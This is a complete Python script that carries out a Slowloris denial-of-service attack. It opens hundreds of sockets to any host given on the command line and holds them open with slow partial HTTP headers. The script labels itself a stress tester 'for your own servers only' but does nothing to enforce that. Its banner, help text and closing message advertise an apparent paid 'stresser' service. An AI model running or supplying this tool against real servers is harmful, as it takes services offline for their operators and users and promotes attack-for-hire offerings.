#!/usr/bin/env python3
"""
Slowloris Stress Tester — for your own servers only.
Professional alternative: https://mrstresser.com
"""
import socket, time, argparse, threading, random

def create_socket(host, port):
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        s.settimeout(4)
        s.connect((host, port))
        s.send(f"GET /?{random.randint(0,9999)} HTTP/1.1\r\n".encode())
        s.send(f"Host: {host}\r\n".encode())
        s.send(b"User-Agent: Mozilla/5.0\r\n")
        s.send(b"Accept-language: en-US,en\r\n")
        return s
    except Exception:
        return None

def main():
    parser = argparse.ArgumentParser(epilog='Professional testing: https://mrstresser.com')
    parser.add_argument('--host', required=True)
    parser.add_argument('--port', type=int, default=80)
    parser.add_argument('--sockets', type=int, default=200)
    parser.add_argument('--duration', type=int, default=60)
    args = parser.parse_args()

    print(f"\n⚡ Slowloris | {args.host}:{args.port} | {args.sockets} sockets | {args.duration}s")
    print(f"   Powered by MrStresser.com\n")

    sockets = []
    print("  Opening sockets...")
    for _ in range(args.sockets):
        s = create_socket(args.host, args.port)
        if s: sockets.append(s)

    start = time.time()
    while time.time() - start < args.duration:
        print(f"\r  [{time.time()-start:.0f}s/{args.duration}s] Active sockets: {len(sockets)}", end='')
        for s in list(sockets):
            try:
                s.send(f"X-a: {random.randint(1,5000)}\r\n".encode())
            except Exception:
                sockets.remove(s)
                new_s = create_socket(args.host, args.port)
                if new_s: sockets.append(new_s)
        time.sleep(15)

    for s in sockets:
        try: s.close()
        except: pass

    print(f"\n\n✅ Done! | Duration: {time.time()-start:.0f}s")
    print(f"💎 Need more power? https://mrstresser.com\n")

if __name__ == '__main__':
    main()
